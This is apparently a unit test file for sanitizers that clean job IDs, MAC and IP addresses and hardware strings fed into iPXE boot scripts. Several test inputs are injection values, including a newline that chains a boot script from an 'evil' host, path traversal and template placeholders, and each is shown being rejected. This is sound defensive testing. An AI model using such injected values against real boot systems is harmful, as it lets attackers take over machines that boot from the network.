import { describe, expect, it } from 'vitest';

import {
  sanitizeChainFact,
  sanitizeChainFacts,
  sanitizeChainIp,
  sanitizeChainJobId,
  sanitizeChainMac,
  sanitizeHardwareFact,
} from '../chain.helpers.js';

describe('sanitizeChainJobId', () => {
  it('passes through a conforming job_id', () => {
    expect(sanitizeChainJobId('job_123-abc.def:ghi')).toBe('job_123-abc.def:ghi');
    expect(sanitizeChainJobId('')).toBe('');
  });

  it('drops a newline-bearing job_id so it cannot inject iPXE script lines', () => {
    expect(sanitizeChainJobId('job1\nchain http://evil/boot.ipxe')).toBe('');
    expect(sanitizeChainJobId('job1\r\nshell')).toBe('');
  });

  it('drops job_ids with spaces or other control/injection characters', () => {
    expect(sanitizeChainJobId('job with spaces')).toBe('');
    expect(sanitizeChainJobId('job${x}')).toBe('');
    expect(sanitizeChainJobId('job/../../etc')).toBe('');
  });
});

describe('sanitizeChainMac', () => {
  it('canonicalizes valid burned-in unicast 48-bit MACs', () => {
    expect(sanitizeChainMac('00-11-22-33-44-55', true)).toBe('00:11:22:33:44:55');
    expect(sanitizeChainMac('7C:C2:55:92:02:9C', true)).toBe('7c:c2:55:92:02:9c');
    expect(sanitizeChainMac('0cc4.7add.eeff', true)).toBe('0c:c4:7a:dd:ee:ff');
  });

  it('strips locally-administered MACs when stripLaa is true and preserves them when false', () => {
    expect(sanitizeChainMac('02:11:22:33:44:55', true)).toBe('');
    expect(sanitizeChainMac('be:3a:f2:b6:05:9f', true)).toBe('');
    expect(sanitizeChainMac('52:54:00:da:00:01', true)).toBe('');
    expect(sanitizeChainMac('52:54:00:da:00:01', false)).toBe('52:54:00:da:00:01');
  });

  it.each([
    '',
    'not-a-mac',
    '00:11',
    '00::11::22::33::44::55',
    '00:00:00:00:00:00',
    'ff:ff:ff:ff:ff:ff',
    '01:00:5e:00:00:01',
    '00:11:22:33:44:55\n',
  ])(
    'drops invalid, zero, broadcast, multicast, or control-bearing MAC %j',
    (value) => {
      expect(sanitizeChainMac(value, false)).toBe('');
    },
  );
});

describe('sanitizeChainIp', () => {
  it.each(['10.0.0.42', '192.168.105.10', '2001:db8::1', 'fe80::1'])('accepts valid IP %j', (ip) => {
    expect(sanitizeChainIp(ip)).toBe(ip);
  });

  it.each([
    '',
    'not-an-ip',
    '10.0.0.1/24',
    '10.0.0.1\n',
    '10.0.0.1\nchain',
    '0.0.0.0',
    '255.255.255.255',
    '127.0.0.1',
    '127.0.1.1',
    '::',
    '0:0:0:0:0:0:0:0',
    '::1',
    '0:0:0:0:0:0:0:1',
    '::ffff:127.0.0.1',
    '::ffff:0.0.0.0',
    '::ffff:255.255.255.255',
  ])('drops invalid, unspecified, broadcast, or loopback IP %j', (ip) => {
    expect(sanitizeChainIp(ip)).toBe('');
  });
});

describe('sanitizeHardwareFact', () => {
  it('trims valid SMBIOS strings', () => {
    expect(sanitizeHardwareFact('  Dell Inc.  ')).toBe('Dell Inc.');
    expect(sanitizeHardwareFact('SN-12345')).toBe('SN-12345');
  });

  it.each([
    '',
    '   ',
    'To Be Filled By O.E.M.',
    'Default string',
    '00000000-0000-0000-0000-000000000000',
    'ffffffff-ffff-ffff-ffff-ffffffffffff',
    'SN\nINJECT',
    'SN-1\n',
    'Dell\x00Inc',
    'bad\x7fchar',
  ])('drops placeholder or control-bearing hardware string %j', (value) => {
    expect(sanitizeHardwareFact(value)).toBe('');
  });
});

describe('sanitizeChainFact', () => {
  it('dispatches MAC, IP, hardware, and fallback fields through one table', () => {
    expect(sanitizeChainFact('mac', '00-11-22-33-44-55', true)).toBe('00:11:22:33:44:55');
    expect(sanitizeChainFact('ipmi_mac', '02:11:22:33:44:55', true)).toBe('');
    expect(sanitizeChainFact('ip', '0.0.0.0', true)).toBe('');
    expect(sanitizeChainFact('ipmi_ip', '10.0.0.9', true)).toBe('10.0.0.9');
    expect(sanitizeChainFact('serial', 'To Be Filled By O.E.M.', true)).toBe('');
    expect(sanitizeChainFact('platform', 'efi', true)).toBe('efi');
    expect(sanitizeChainFact('platform', 'efi\nchain', true)).toBe('');
  });
});

describe('sanitizeChainFacts', () => {
  it('strips LAA MACs, invalid IPs, placeholders, and control chars across all pending fields', () => {
    expect(
      sanitizeChainFacts(
        {
          mac: '02:aa:bb:cc:dd:ee',
          ip: '0.0.0.0',
          manufacturer: 'To Be Filled By O.E.M.',
          ipmi_mac: 'be:3a:f2:b6:05:9f',
          ipmi_ip: 'not-an-ip',
          ipmi_tag: 'tag\nnewline',
          serial: 'SN-REAL-1',
          board_serial: 'Default string',
          chassis_serial: 'CS-1',
          system_uuid: '00000000-0000-0000-0000-000000000000',
          platform: 'efi',
          buildarch: 'x86_64',
        },
        { stripLaaMacs: true },
      ),
    ).toEqual({
      mac: '',
      ip: '',
      manufacturer: '',
      ipmi_mac: '',
      ipmi_ip: '',
      ipmi_tag: '',
      serial: 'SN-REAL-1',
      board_serial: '',
      chassis_serial: 'CS-1',
      system_uuid: '',
      platform: 'efi',
      buildarch: 'x86_64',
    });
  });
});
